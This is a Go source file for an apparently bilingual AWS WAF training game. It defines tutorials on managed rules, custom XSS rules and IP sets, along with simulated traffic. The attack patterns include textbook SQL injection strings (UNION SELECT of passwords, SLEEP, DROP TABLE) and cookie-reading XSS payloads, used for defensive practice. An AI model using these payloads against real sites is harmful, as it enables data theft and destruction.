package scenario

import (
	"fmt"
	"math/rand/v2"
	"net/url"
	"strconv"
	"time"
)

// 送信元 IP はすべてドキュメント用アドレス (RFC 5737) を X-Forwarded-For に入れて表現する。
//
//	203.0.113.0/24  : 一般ユーザー（.200 は社内 NAT）
//	198.51.100.0/24 : 攻撃者（.66 はブルートフォース、.77 は大量アクセス担当）
//	192.0.2.10-11   : 運営オフィス
//	192.0.2.64/26   : 検索エンジン (Googlebot) の公開 IP 範囲
//	192.0.2.201     : 攻撃者リストの単独 IP
//	192.0.2.208/28  : 攻撃者リストのネットワーク
//	192.0.2.224/28  : 上のすぐ隣にある一般ユーザーのネットワーク
const (
	officeIP1    = "192.0.2.10"
	officeIP2    = "192.0.2.11"
	googleRange  = "192.0.2.64/26"
	blockedIP    = "192.0.2.201"
	blockedRange = "192.0.2.208/28"
	corpNATIP    = "203.0.113.200"
	bruteForceIP = "198.51.100.66"
	floodIP      = "198.51.100.77"
)

const googlebotUA = "Mozilla/5.0 (compatible; Googlebot/2.1; +http://www.google.com/bot.html)"

var browserUAs = []string{
	"Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/141.0.0.0 Safari/537.36",
	"Mozilla/5.0 (Macintosh; Intel Mac OS X 15_6) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/19.0 Safari/605.1.15",
	"Mozilla/5.0 (X11; Linux x86_64; rv:144.0) Gecko/20100101 Firefox/144.0",
	"Mozilla/5.0 (iPhone; CPU iPhone OS 19_0 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/19.0 Mobile/15E148 Safari/604.1",
	"Mozilla/5.0 (Linux; Android 16; Pixel 10) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/141.0.0.0 Mobile Safari/537.36",
}

var searchTerms = []string{"shoes", "red t-shirt", "coffee beans", "ノートパソコン", "summer sale", "gift card", "wireless earbuds", "登山 リュック"}

var comments = []string{
	"Great product, arrived quickly!",
	"サイズ感ぴったりでした。リピートします。",
	"The color is slightly different from the photo, but still nice.",
	"Would love to see this in blue.",
	"梱包が丁寧で好印象です",
	"5 stars - works as described :)",
}

var (
	clearNote = T(
		"クリア条件: スコア "+strconv.Itoa(TutorialClearScore)+" 点以上。",
		"To clear: score "+strconv.Itoa(TutorialClearScore)+" or higher.",
	)
	waitAndStart = S(T(
		"30〜60 秒ほど待ってから「攻撃開始」を押します。",
		"Wait 30–60 seconds for the change to propagate, then press \"Start attack\".",
	), T(
		"保存したルールは、すぐには効きません。AWS WAF の全体に行き渡るまで、通常 1 分ほどかかります。待たずに始めると最初の数件がすり抜けることがあり、結果に「反映が終わっていなかった可能性があります」と表示されます。",
		"Saved rules don't take effect instantly: a change usually takes about a minute to reach all of AWS WAF. If you start right away, the first few requests may slip through, and the result will point out that your rule may not have finished propagating.",
	))
	addOwnRule = S(T(
		"{acl} の「ルール」(Rules) 画面で「ルールを追加」(Add rule) を押します。",
		"On the \"Rules\" page of {acl}, choose \"Add rule\".",
	), T(
		"「ルール」画面は、「保護パック (ウェブ ACL)」(Protection packs (web ACLs)) の一覧で {acl} を選び、右のパネルの「ルールを管理」(Manage rules) から開けます。",
		"To open the \"Rules\" page, select {acl} in the \"Protection packs (web ACLs)\" list and choose \"Manage rules\" in the panel on the right.",
	), T(
		"「ルールタイプ」(Rule type) で、作るルールの種類を選びます。カスタムルールは検査する場所と条件を自由に組み立てます。レートベースのルールは同じ送信元から一定時間内に何回来たかで、IP ベースのルールは送信元の IP で、地域ベースのルールは国で判定します。AWS マネージドルールグループと AWS Marketplace ルールグループは、用意されたルールのまとまりを使います。カスタムルールグループは、自分で作ったルールグループをまとめて追加します。",
		"\"Rule type\" chooses the kind of rule. A custom rule lets you freely combine what to inspect and how to match it. A rate-based rule decides by how many requests the same source sends in a time window, an IP-based rule by the source IP, and a geo-based rule by country. AWS-managed rule groups and AWS Marketplace rule groups use ready-made sets of rules. A custom rule group adds a rule group you created as a whole.",
	))
	blockAndSave = S(T(
		"「ルールアクション」(Rule action) の「アクション」(Action) で「Block」を選び、ページ下の「ルールを追加」(Add rule) を押します。",
		"Under \"Rule action\", set \"Action\" to \"Block\", then choose \"Add rule\" at the bottom of the page.",
	), T(
		"Action は、ルールに一致したリクエストをどうするかです。Allow は許可、Block は拒否します (既定では 403 を返します。Custom response で応答コードや本文を変えることもできます)。どちらもそこで評価を終えます。",
		"The action is what happens to requests that match the rule. Allow lets them through and Block rejects them (with a 403 by default; you can change the status code and body with a custom response). Both end the evaluation there.",
	), T(
		"Count は一致を記録するだけで、評価を続けます。新しいルールを本番で試運転するときに使います。CAPTCHA と Challenge は、パズルやブラウザかどうかのチェックを挟み、通過したものだけを通します。",
		"Count only records the match and keeps evaluating, which is useful for trial-running a new rule in production. CAPTCHA and Challenge insert a puzzle or a browser check and only let through requests that pass.",
	), T(
		"「ルールを追加」を押すと、そのまま Web ACL に保存されます。順番は「ルール構成」(Rule configuration) の「優先度」(Priority) で選べ、既定の「最後のルールの後」(After the last rule) なら一覧のいちばん下に入ります。ルールは優先度の数字が小さい順に評価され、Allow や Block に一致した時点で止まります。どのルールにも一致しなかったリクエストには、Web ACL のデフォルトのアクション (この環境では Allow) が使われます。",
		"Choosing \"Add rule\" saves the rule to the web ACL right away. You can choose its position with \"Priority\" under \"Rule configuration\"; the default, \"After the last rule\", puts it at the bottom of the list. Rules are evaluated from the lowest priority number up, and evaluation stops at the first Allow or Block match. Requests that match no rule get the web ACL's default action (Allow in this environment).",
	))
	// X-Forwarded-For から IP を取る設定の説明。IP セットのルールとレートベースルールで共通。
	xffInHeader = T(
		"「送信元 IP アドレス」(Source IP address) は、AWS WAF に直接つないできた相手の IP です。CDN やプロキシの後ろにあるサイトでは、これは CDN やプロキシの IP になり、本当のお客様の IP ではありません。「ヘッダーの IP アドレス」(IP address in header) を選ぶと、X-Forwarded-For のようなヘッダーに書かれた IP で判定できます。",
		"\"Source IP address\" is the IP of whoever connected directly to AWS WAF. For a site behind a CDN or proxy, that's the CDN's or proxy's IP, not the real customer's. Choose \"IP address in header\" to decide by an IP written in a header such as X-Forwarded-For.",
	)
	xffFormat = T(
		"X-Forwarded-For には、経由したプロキシが順に IP を書き足していきます。たとえば X-Forwarded-For: 198.51.100.7, 203.0.113.10 なら、先頭 (左端) の 198.51.100.7 が最初にリクエストを送ったお客様、末尾 (右端) の 203.0.113.10 がサイトにいちばん近いプロキシが書き足した IP です。",
		"Each proxy along the way appends an IP to X-Forwarded-For. For example, in X-Forwarded-For: 198.51.100.7, 203.0.113.10, the first (leftmost) 198.51.100.7 is the customer who sent the request, and the last (rightmost) 203.0.113.10 was appended by the proxy closest to the site.",
	)
	xffSpoof = T(
		"注意: X-Forwarded-For はクライアントが自分で好きな値を書けるので、先頭の IP は偽装できます。本番では、自分の CDN が X-Forwarded-For を上書きする構成にするか、自分の CDN やロードバランサーが書き足した位置を使うのが安全です。この演習では「CDN がお客様の本当の IP を先頭に入れている」という設定なので、先頭の IP を使います。",
		"Caution: clients can write anything they like into X-Forwarded-For, so the first IP can be spoofed. In production, it's safer to have your own CDN overwrite X-Forwarded-For, or to use the position your own CDN or load balancer appends. In this exercise, the CDN puts the customer's real IP first, so you use the first IP.",
	)
	xffFallback = T(
		"「IP アドレスフォールバックが無効です」(Invalid IP address fallback) は、ヘッダーの値が IP として読めなかったときの扱いです (ヘッダーそのものがないときは、いつも一致しないとみなされます)。一致 (Match) は一致したとみなし (Block ならブロック)、一致なし (No match) は一致しなかったとみなします。既定は一致なので、今回は壊れたヘッダーの通信まで止めないように一致なしに変えます。",
		"\"Invalid IP address fallback\" decides what happens when the header's value isn't a valid IP (a request without the header is always treated as no match). Match treats it as a match (blocked, if the action is Block), and No match treats it as no match. The default is Match, so change it to No match here so that requests with a malformed header aren't blocked.",
	)
	// コンソールで「IP アドレスをヘッダーから取る」設定 (IP セットのルール用)。
	xffStep = S(T(
		"「ルール設定」(Rule configuration) を開き、「オリジンの送信元 IP アドレス」(Source IP address for origin) で「ヘッダーの IP アドレス」(IP address in header) を選びます。「ヘッダーフィールド名」は X-Forwarded-For、「ヘッダー内の位置」(Position inside header) は「最初の IP アドレス」(First IP address)、「IP アドレスフォールバックが無効です」(Invalid IP address fallback) は「一致なし」(No match) にします。",
		"Expand \"Rule configuration\" and, under \"Source IP address for origin\", choose \"IP address in header\". Set \"Header field name\" to X-Forwarded-For, \"Position inside header\" to \"First IP address\", and \"Invalid IP address fallback\" to \"No match\".",
	), xffInHeader, xffFormat, T(
		"「ヘッダー内の位置」は、ヘッダーに並んだ IP のどれを調べるかです。既定は「最後の IP アドレス」なので、忘れずに変えます。最初の IP アドレスは先頭 (左端) の IP、つまり最初にリクエストを送ったお客様の IP を調べます。最後の IP アドレスは末尾 (右端) の IP、つまりサイトにいちばん近いプロキシが書き足した IP を調べます。任意の IP アドレスは、並んだ IP のどれか 1 つでも IP セットに載っていれば一致とみなします (IP が 10 個を超えるときは、末尾の 10 個だけを調べます)。",
		"\"Position inside header\" chooses which IP in the header to inspect. The default is \"Last IP address\", so remember to change it. First IP address inspects the first (leftmost) IP, i.e. the customer who sent the request. Last IP address inspects the last (rightmost) IP, i.e. the one appended by the proxy closest to the site. Any IP address matches if any IP in the list is in the IP set (if there are more than 10, only the last 10 are inspected).",
	), xffSpoof, xffFallback)
	xffNote = T(
		"このサイトは CDN の後ろにあるため、本当のアクセス元 IP は X-Forwarded-For ヘッダーの先頭に入っています。",
		"This site sits behind a CDN, so the real client IP is the first address in the X-Forwarded-For header.",
	)
	lblBrowse  = T("一般ユーザーの閲覧", "Regular users browsing")
	lblComment = T("一般ユーザーの口コミ投稿", "Regular users posting reviews")
)

func pick[T any](r *rand.Rand, xs []T) T { return xs[r.IntN(len(xs))] }

func browserUA(r *rand.Rand) string { return pick(r, browserUAs) }

func userIP(r *rand.Rand) string { return fmt.Sprintf("203.0.113.%d", 1+r.IntN(199)) }

func attackerIP(r *rand.Rand) string {
	for {
		n := 1 + r.IntN(253)
		if n != 66 && n != 77 {
			return fmt.Sprintf("198.51.100.%d", n)
		}
	}
}

func googleIP(r *rand.Rand) string { return fmt.Sprintf("192.0.2.%d", 64+r.IntN(64)) }

func officeIP(r *rand.Rand) string { return pick(r, []string{officeIP1, officeIP2}) }

func q(key, value string) string { return key + "=" + url.QueryEscape(value) }

func form(kv ...string) string {
	v := url.Values{}
	for i := 0; i+1 < len(kv); i += 2 {
		v.Set(kv[i], kv[i+1])
	}
	return v.Encode()
}

func get(r *rand.Rand, path, rawQuery string) Request {
	return Request{Path: path, RawQuery: rawQuery, Headers: map[string]string{"User-Agent": browserUA(r)}, ClientIP: userIP(r)}
}

func post(r *rand.Rand, path, body string) Request {
	return Request{
		Method:   "POST",
		Path:     path,
		Body:     body,
		Headers:  map[string]string{"User-Agent": browserUA(r), "Content-Type": "application/x-www-form-urlencoded"},
		ClientIP: userIP(r),
	}
}

// browse は一般ユーザーの閲覧。どのシナリオでも誤検知の確認に使う。
func browse(r *rand.Rand) Request {
	switch r.IntN(3) {
	case 0:
		return get(r, "/", "")
	case 1:
		return get(r, "/search", q("q", pick(r, searchTerms)))
	default:
		return get(r, "/products/"+strconv.Itoa(100+r.IntN(900)), "")
	}
}

func fromAttacker(req Request, r *rand.Rand) Request {
	req.ClientIP = attackerIP(r)
	return req
}

func comment(r *rand.Rand, text string) Request {
	return post(r, "/comment", form("product", strconv.Itoa(100+r.IntN(900)), "comment", text))
}

func benignComment(r *rand.Rand) Request { return comment(r, pick(r, comments)) }

func withUA(req Request, ua string) Request {
	req.Headers["User-Agent"] = ua
	return req
}

func init() {
	registerTutorials()
	registerJA4Tutorial()
	registerGames()
	registerJA4Game()
	registerLabs()
}

// ---------------------------------------------------------------------------
// チュートリアル: AWS WAF の基本機能を 1 つずつ、手順を見ながら設定する
// ---------------------------------------------------------------------------

func registerTutorials() {
	register(&Scenario{
		ID:       "tutorial-1-sqli",
		Title:    T("チュートリアル 1: マネージドルールで SQL インジェクションを止める", "Tutorial 1: Stop SQL injection with a managed rule group"),
		Tutorial: true,
		Summary: T(
			"検索ページに SQL インジェクションが届きます。AWS が用意したマネージドルールグループを追加して防ぎます。",
			"SQL injection is hitting the search page. Add an AWS managed rule group to block it.",
		),
		Topics: []Text{T("マネージドルールグループ", "Managed rule groups"), T("Web ACL の基本", "Web ACL basics")},
		Briefing: []Text{
			T("あなたは EC サイトのセキュリティ担当です。検索ページ /search の q パラメータに、SQL 文を混ぜ込んだリクエストが届き始めました。",
				"You are in charge of security for an online shop. Requests with SQL fragments mixed into the q parameter of the search page (/search) have started arriving."),
			T("AWS WAF には、よくある攻撃をまとめて防ぐ「マネージドルールグループ」が用意されています。まずはこれを使ってみましょう。",
				"AWS WAF offers \"managed rule groups\" that block common attacks out of the box. Let's start with one of those."),
			T("一般のお客様の検索も同時に届きます。お客様の検索はブロックしないでください。",
				"Regular customers are searching at the same time. Don't block their searches."),
			clearNote,
		},
		Steps: []Step{
			S(T("AWS マネジメントコンソールで「WAF と Shield」(WAF & Shield) を開きます。", "Open \"WAF & Shield\" in the AWS Management Console."),
				T("AWS WAF と、DDoS 対策の AWS Shield は、同じ「WAF と Shield」の画面にまとまっています。Web ACL の一覧は、左メニューの「保護パック (ウェブ ACL)」(Protection packs (web ACLs)) です。保護パックは Web ACL の新しい呼び名で、中身は同じです。",
					"AWS WAF and AWS Shield (DDoS protection) share the same \"WAF & Shield\" console. The list of web ACLs is \"Protection packs (web ACLs)\" in the left menu. A protection pack is the new name for a web ACL; they work the same.")),
			S(T("リージョンを {region} に切り替え、「保護パック (ウェブ ACL)」の一覧で {acl} を選び、右のパネルの「ルールを管理」(Manage rules) を押します。（画面上部のリンクから WAF のコンソールを直接開けます）",
				"Switch the region to {region}, select {acl} in the \"Protection packs (web ACLs)\" list, and choose \"Manage rules\" in the panel on the right. (You can open the WAF console directly from the link at the top of this page.)"),
				T("Web ACL は、ルールを並べたリストです。ALB や CloudFront などのリソースに関連付けると、そのリソースに届くリクエストを上から順にルールで調べます。",
					"A web ACL is an ordered list of rules. Once associated with a resource such as an ALB or CloudFront, it checks every request to that resource against the rules in order."),
				T("Web ACL には 2 種類の範囲があります。Regional は ALB・API Gateway・AppSync などリージョンのリソース用で、使うリージョンで作ります。CloudFront 用は「Global (CloudFront)」で作ります。この演習の ALB は {region} にあるので、Regional の Web ACL を使います。",
					"Web ACLs come in two scopes. Regional is for regional resources such as ALB, API Gateway, and AppSync, and is created in the region where you use it. For CloudFront, choose \"Global (CloudFront)\". The ALB in this exercise is in {region}, so you use a regional web ACL.")),
			S(T("パネルに「新しいルール管理のご紹介」(Introducing new rule management) が出たら「Try it out now」を押して、全画面の「ルール」(Rules) 画面を開きます。",
				"If the panel shows \"Introducing new rule management\", choose \"Try it out now\" to open the full-page \"Rules\" page."),
				T("この手順は、新しいルール管理画面に合わせて書いています。一度切り替えると、次からは「ルールを管理」で直接この画面が開きます。",
					"These steps follow the new rule management experience. Once you switch, \"Manage rules\" opens this page directly from then on."),
				T("「ルール」画面の右上の「新しいルール管理をオプトアウト」(Opt out of new rule management) で元の画面に戻すと、ルールの追加はパネルの中で行い、ボタンや項目の名前も少し違います。迷ったら新しい画面に戻してください。",
					"If you go back to the original layout with \"Opt out of new rule management\" at the top right of the \"Rules\" page, rules are added inside the panel and some button and field names differ. If in doubt, switch back to the new experience.")),
			S(T("「ルールを追加」(Add rule) を押し、「ルールタイプ」(Rule type) で「AWS マネージドルールグループ」(AWS-managed rule group) を選びます。", "Choose \"Add rule\", then set \"Rule type\" to \"AWS-managed rule group\"."),
				T("マネージドルールグループは、よくある攻撃を防ぐルールをまとめたものです。中身は提供元が更新してくれるので、自分で攻撃のパターンを調べて書かなくても使えます。",
					"A managed rule group bundles rules against common attacks. The provider keeps them up to date, so you can use them without researching and writing attack patterns yourself."),
				T("一覧は「無料」(Free) と「有料」に分かれていて、ほとんどは追加料金なしで使えます。Bot Control やアカウント乗っ取り対策などは有料です (2027 年 2 月からは、Bot Control の共通の保護は追加料金なしになり、高度な保護はリクエスト数に応じた料金になります)。AWS Marketplace の出品者が提供するものも有料です。",
					"The list is split into \"Free\" and paid groups, and most come at no extra charge. Bot Control, account takeover prevention, and a few others cost extra (from February 2027, Bot Control's common protections have no extra charge, and advanced protections are charged per request). Rule groups from AWS Marketplace sellers cost extra too.")),
			S(T("「AWS マネージドルールグループ名」(AWS-managed rule group name) の一覧から「SQL database」(AWSManagedRulesSQLiRuleSet) を選びます。",
				"From the \"AWS-managed rule group name\" list, choose \"SQL database\" (AWSManagedRulesSQLiRuleSet)."),
				T("SQL database は、クエリ文字列・Body・Cookie・URI パスなどに SQL インジェクションの形がないかを調べるルールグループです。",
					"SQL database is a rule group that looks for SQL injection patterns in the query string, body, cookies, URI path, and more."),
				T("選ぶと「マネージドルールグループの設定」の画面になります。「バージョン」(Version) の固定や、「ルールオーバーライド」(Rule overrides) で個別のルールのアクションを Count などに変えることができます。今回は既定のままで構いません。正規の通信を誤って止めるときの直し方は、ラボの Level 4 で練習します。",
					"Choosing it opens the managed rule group settings. You can pin the \"Version\" or use \"Rule overrides\" to change individual rules' actions (to Count, for example). Keep the defaults this time. You'll practice fixing a managed rule that blocks legitimate traffic in Lab Level 4."),
				T("ルールには、重さを表す WCU (Web ACL capacity units) があります。一覧の「キャパシティ」(Capacity) がそれで、SQL database は 200 WCU です。1 つの Web ACL で追加料金なしに使える WCU は 1,500 までです。2027 年 2 月からは WCU の追加料金がなくなり、既定で 2,500 まで使えます (それ以上は上限の引き上げを申請します)。",
					"Each rule has a cost measured in WCU (web ACL capacity units), shown as \"Capacity\" in the list; SQL database uses 200 WCU. A web ACL can use up to 1,500 WCU at no extra charge. From February 2027, there is no WCU charge, and a web ACL can use up to 2,500 WCU by default (request a quota increase for more).")),
			S(T("優先度 (Priority) は既定のまま、ページ下の「ルールを追加」(Add rule) を押します。", "Keep the default priority and choose \"Add rule\" at the bottom of the page."),
				T("ルールは優先度の数字が小さい順 (画面の上から順) に評価され、Allow や Block に一致した時点で止まります。どのルールにも一致しなかったリクエストには、Web ACL の Default action (この環境では Allow) が使われます。",
					"Rules are evaluated from the lowest priority number (top of the list) down, and evaluation stops at the first Allow or Block match. Requests that match no rule get the web ACL's default action (Allow in this environment)."),
				T("「ルールを追加」を押すと、そのまま Web ACL に保存されます。",
					"Choosing \"Add rule\" saves it to the web ACL right away.")),
			waitAndStart,
		},
		Duration: 30 * time.Second,
		Patterns: []Pattern{
			{Attack, T("OR 1=1 による認証回避", "Auth bypass with OR 1=1"), 10, func(r *rand.Rand) Request {
				return fromAttacker(get(r, "/search", q("q", "' OR '1'='1")), r)
			}},
			{Attack, T("UNION SELECT による情報窃取", "Data theft with UNION SELECT"), 10, func(r *rand.Rand) Request {
				return fromAttacker(get(r, "/search", q("q", "1' UNION SELECT username,password FROM users--")), r)
			}},
			{Attack, T("時間差を使うブラインド SQLi", "Time-based blind SQLi"), 10, func(r *rand.Rand) Request {
				return fromAttacker(get(r, "/search", q("q", "1' AND SLEEP(5)--")), r)
			}},
			{Attack, T("スタッククエリ", "Stacked query"), 10, func(r *rand.Rand) Request {
				return fromAttacker(get(r, "/search", q("q", "1'; DROP TABLE products;--")), r)
			}},
			{Benign, T("一般ユーザーの検索・閲覧", "Regular users searching and browsing"), 60, browse},
		},
	})

	register(&Scenario{
		ID:       "tutorial-2-xss",
		Title:    T("チュートリアル 2: カスタムルールで XSS を止める", "Tutorial 2: Stop XSS with a custom rule"),
		Tutorial: true,
		Summary: T(
			"口コミ投稿 (POST /comment) にスクリプトが書き込まれます。自分でルールを組み立てて、リクエストの Body を検査します。",
			"Scripts are being posted to the review form (POST /comment). Build your own rule that inspects the request body.",
		),
		Topics: []Text{T("カスタムルール", "Custom rules"), T("Body の検査", "Inspecting the body"), T("テキスト変換", "Text transformations")},
		Briefing: []Text{
			T("商品の口コミ投稿 POST /comment に、HTML タグやスクリプトを含む投稿が届いています。そのまま表示すると、他のお客様のブラウザでスクリプトが実行されてしまいます（クロスサイトスクリプティング、XSS）。",
				"Posts containing HTML tags and scripts are arriving at the product review form, POST /comment. If they were displayed as-is, the scripts would run in other customers' browsers (cross-site scripting, XSS)."),
			T("今回はマネージドルールではなく、検査する場所と方法を自分で決める「カスタムルール」を作ります。",
				"This time, instead of a managed rule group, you'll build a \"custom rule\" where you decide what to inspect and how."),
			T("フォームの内容は URL エンコードされて Body に入っています（< は %3C になります）。そのまま検査すると見つけられないので、「テキスト変換」でデコードしてから検査します。",
				"Form data is URL-encoded in the body (< becomes %3C). Inspecting it as-is would miss the attack, so use \"text transformations\" to decode it first."),
			clearNote,
		},
		Steps: []Step{
			addOwnRule,
			S(T("「ルールタイプ」で「カスタムルール」(Custom rule) を選び、ページ下の「ルール構成」(Rule configuration) の「ルール名」(Rule name) と「CloudWatch メトリクス名」(CloudWatch metric name) に block-xss と入力します。", "Set \"Rule type\" to \"Custom rule\", and under \"Rule configuration\" at the bottom of the page, enter block-xss as the \"Rule name\" and the \"CloudWatch metric name\"."),
				T("ルール名はルールの名前で、WAF のログにもこの名前で出ます。CloudWatch メトリクス名は、ブロックした数などのグラフに出る名前です。何を止めるルールかがわかる名前にしておくと、あとで調べやすくなります。",
					"The rule name identifies the rule and also appears in WAF logs. The CloudWatch metric name labels graphs such as the number of blocked requests. A name that says what the rule blocks makes later investigation easier."),
				T("カスタムルールは、1 件ずつリクエストの中身を調べるルールです。レートベースのルールは、同じ送信元から一定時間内に何回来たかで判定するルールです (チュートリアル 5 で使います)。",
					"A custom rule inspects each request's contents one by one. A rate-based rule decides by how many requests the same source sends in a time window (you'll use one in Tutorial 5).")),
			S(T("「ルール条件」(Rule condition) の「検査」(Inspect) で「本文」(Body) を選びます。", "Under \"Rule condition\", set \"Inspect\" to \"Body\"."),
				T("「検査」は、リクエストのどこを調べるかです。URI パス、クエリ文字列、単一クエリパラメータ、単一ヘッダー、すべてのヘッダー、Cookie、本文 (Body)、JSON 本文 (JSON body)、HTTP メソッド、JA4 フィンガープリントなどがあります。口コミの本文はフォームで POST されるので、本文を調べます。",
					"Inspect chooses which part of the request to examine: URI path, Query string, Single query parameter, Single header, All headers, Cookies, Body, JSON body, HTTP method, JA4 fingerprint, and more. Review text is POSTed from a form, so you inspect the Body."),
				T("「本文」は Body をそのまま 1 つの文字列として調べます。「JSON 本文」(JSON body) を選ぶと Body を JSON として読み、特定の要素だけを調べることもできます。",
					"\"Body\" inspects the body as a single string. \"JSON body\" parses the body as JSON, and can inspect only specific elements if you want."),
				T("AWS WAF が調べられる Body の大きさには上限があります。ALB は先頭の 8 KB だけで、これは変えられません。CloudFront などは既定で 16 KB で、最大 64 KB まで広げられます (ラボの Level 4 で体験できます)。",
					"AWS WAF can only inspect a limited amount of the body: the first 8 KB on ALB, which can't be changed. CloudFront and some others default to 16 KB and can be raised to 64 KB (try it in Lab Level 4).")),
			S(T("「一致」(Match) で、「攻撃一致条件」の下にある「XSS インジェクション攻撃を含む」(Contains XSS injection attacks) を選びます。", "Set \"Match\" to \"Contains XSS injection attacks\"."),
				T("「一致」は、調べた値をどう判定するかです。文字列の一致 (文字列に完全に一致 / 文字列で始まる / 文字列で終わる / 文字列を含む / 単語を含む)、正規表現、サイズ、SQL インジェクションや XSS の検出などがあります。",
					"Match decides how the inspected value is judged: string matches (Exactly matches string / Starts with string / Ends with string / Contains string / Contains word), regular expressions, size, or SQL injection and XSS detection."),
				T("「XSS インジェクション攻撃を含む」は、AWS WAF に組み込まれた XSS の検出機能です。<script> だけでなく、onerror などのイベント属性や javascript: のような書き方も見つけてくれるので、攻撃の文字列を自分で並べるより漏れが少なくなります。",
					"\"Contains XSS injection attacks\" uses AWS WAF's built-in XSS detection. It catches not just <script> but also event attributes such as onerror and forms like javascript:, so it misses less than listing attack strings yourself.")),
			S(T("条件の行の右端、「次ではない」(Not) の横の歯車アイコンを押して「条件オプション」(Condition options) を開き、「テキスト変換」(Text transformation) で「URL デコード」(URL decode) を選びます。「テキスト変換の追加」(Add text transformation) でもう 1 つ増やし、「HTML エンティティデコード」(HTML entity decode) を選びます。", "Choose the gear icon next to \"Not\" at the right end of the condition row to open \"Condition options\". Under \"Text transformation\", choose \"URL decode\". Then choose \"Add text transformation\" and pick \"HTML entity decode\"."),
				T("テキスト変換は、検査の前に値を整える処理です。攻撃者は %3Cscript%3E (URL エンコード) や &lt;script&gt; (HTML エンティティ) のように書き方を変えて検査をすり抜けようとするので、元の形に戻してから調べます。",
					"Text transformations normalize the value before inspection. Attackers disguise payloads as %3Cscript%3E (URL encoding) or &lt;script&gt; (HTML entities) to slip past checks, so you decode them back first."),
				T("変換は、リストの上から順にすべて適用されてから検査されます。今回は URL デコード → HTML エンティティデコードの順です。小文字 (Lowercase)、ホワイトスペースの圧縮 (Compress whitespace) などもあり、1 つの条件に最大 10 個まで追加できます。",
					"All transformations are applied from the top of the list down before inspection; here, URL decode → HTML entity decode. Others include Lowercase and Compress whitespace, and you can add up to 10 to a condition.")),
			S(T("同じ「条件オプション」の「オーバーサイズ処理」(Oversize handling) で「続行」(Continue) を選びます。", "In the same \"Condition options\", set \"Oversize handling\" to \"Continue\"."),
				T("オーバーサイズ処理 (Oversize handling) は、Body が検査の上限 (ALB は 8 KB) を超えたときの扱いです。続行 (Continue) は上限までの部分だけを調べます。一致 (Match) は一致したとみなし (Block ならブロック)、一致なし (No match) は一致しなかったとみなします。最初は空欄なので、必ず選びます。",
					"Oversize handling decides what happens when the body exceeds the inspection limit (8 KB on ALB). Continue inspects only the part within the limit. Match treats the request as a match (blocked, if the action is Block), and No match treats it as no match. It starts out blank, so be sure to choose one."),
				T("続行だと、上限より後ろに攻撃を置かれるとすり抜けます。一方、一致にすると大きな正規の投稿まで止めてしまいます。この使い分けは、ラボの Level 4「8 KB の壁」で練習します。",
					"With Continue, an attack placed beyond the limit slips through; with Match, large legitimate posts get blocked too. You'll practice this trade-off in Lab Level 4, \"The 8 KB wall\".")),
			blockAndSave,
			waitAndStart,
		},
		Duration: 30 * time.Second,
		Patterns: []Pattern{
			{Attack, T("script タグ", "script tag"), 12, func(r *rand.Rand) Request {
				return fromAttacker(comment(r, "<script>alert(document.cookie)</script>"), r)
			}},
			{Attack, T("img タグの onerror", "img tag with onerror"), 12, func(r *rand.Rand) Request {
				return fromAttacker(comment(r, `<img src=x onerror=alert(1)>`), r)
			}},
			{Attack, T("svg の onload", "svg with onload"), 12, func(r *rand.Rand) Request {
				return fromAttacker(comment(r, `<svg onload=alert(1)>`), r)
			}},
			{Benign, lblComment, 30, benignComment},
			{Benign, lblBrowse, 30, browse},
		},
	})

	register(&Scenario{
		ID:       "tutorial-3-ipset",
		Title:    T("チュートリアル 3: IP セットで攻撃者をブロックする", "Tutorial 3: Block attackers with an IP set"),
		Tutorial: true,
		Summary: T(
			"攻撃者リストに載っている IP アドレスからのアクセスを、IP セットを使ってまとめてブロックします。",
			"Use an IP set to block every address on a threat list in one go.",
		),
		Topics: []Text{T("IP セット", "IP sets"), T("CIDR 表記", "CIDR notation"), T("X-Forwarded-For", "X-Forwarded-For")},
		Briefing: []Text{
			T("セキュリティベンダーから攻撃者リストが届きました。次の IP アドレスからのアクセスをすべて止めてください。",
				"A security vendor sent you a list of attacker addresses. Block all traffic from the following:"),
			T("・"+blockedIP+"（単独の IP アドレス）", "• "+blockedIP+" (a single address)"),
			T("・"+blockedRange+"（192.0.2.208 〜 192.0.2.223 の 16 個）", "• "+blockedRange+" (the 16 addresses 192.0.2.208–192.0.2.223)"),
			T("このサイトは CDN の後ろにあるため、ALB から見た送信元 IP はすべて CDN のものになります。本当のアクセス元 IP は X-Forwarded-For ヘッダーの先頭に入っています。",
				"This site sits behind a CDN, so to the ALB every request appears to come from the CDN. The real client IP is the first address in the X-Forwarded-For header."),
			T("すぐ隣の 192.0.2.224 〜 192.0.2.239 には一般のお客様がいます。範囲を広げすぎないように注意してください。",
				"Regular customers are in the neighboring range 192.0.2.224–192.0.2.239. Be careful not to make the range too wide."),
			clearNote,
		},
		Steps: []Step{
			S(T("WAF と Shield の左メニューで「IP セット」(IP sets) を開き、「IP アドレスセットを作成」(Create IP address set) を押します。作成画面の「スコープ」(Scope) は「リージョン別」(Regional)、画面右上のリージョンは {region} にします。",
				"In the WAF & Shield left menu, open \"IP sets\" and click \"Create IP address set\". On the creation page, set \"Scope\" to \"Regional\" and make sure the Region at the top right is {region}."),
				T("IP セットは、IP アドレスの一覧を Web ACL とは別に保存しておく部品です。複数のルールや Web ACL から使い回せて、一覧を書き換えると、使っているすべてのルールに反映されます。",
					"An IP set is a list of IP addresses stored separately from the web ACL. Several rules and web ACLs can share it, and editing the list updates every rule that uses it."),
				T("IP セットは、使う Web ACL と同じ範囲 (同じリージョン、または Global (CloudFront)) に作る必要があります。",
					"An IP set must be created in the same scope as the web ACL that uses it (the same region, or Global (CloudFront)).")),
			S(T("「IP セット名」(IP set name) に {acl}-blocked-ips と入力し、「IP バージョン」(IP version) は IPv4 のままにします。(IP セットの名前は {acl}- で始める決まりです)", "Enter {acl}-blocked-ips as the \"IP set name\" and keep \"IP version\" as IPv4. (IP set names must start with {acl}-.)"),
				T("1 つの IP セットには、IPv4 か IPv6 のどちらか一方しか入れられません。両方を止めたいときは、IP セットを 2 つ作ります。",
					"An IP set holds either IPv4 or IPv6 addresses, not both. To block both, create two IP sets."),
				T("名前の決まりはこの演習だけのものです。ほかの参加者の IP セットと混ざらないように、権限で {acl}- で始まる名前しか作れないようにしています。",
					"The naming rule is specific to this exercise: permissions only allow names starting with {acl}- so that your IP sets don't mix with other players'.")),
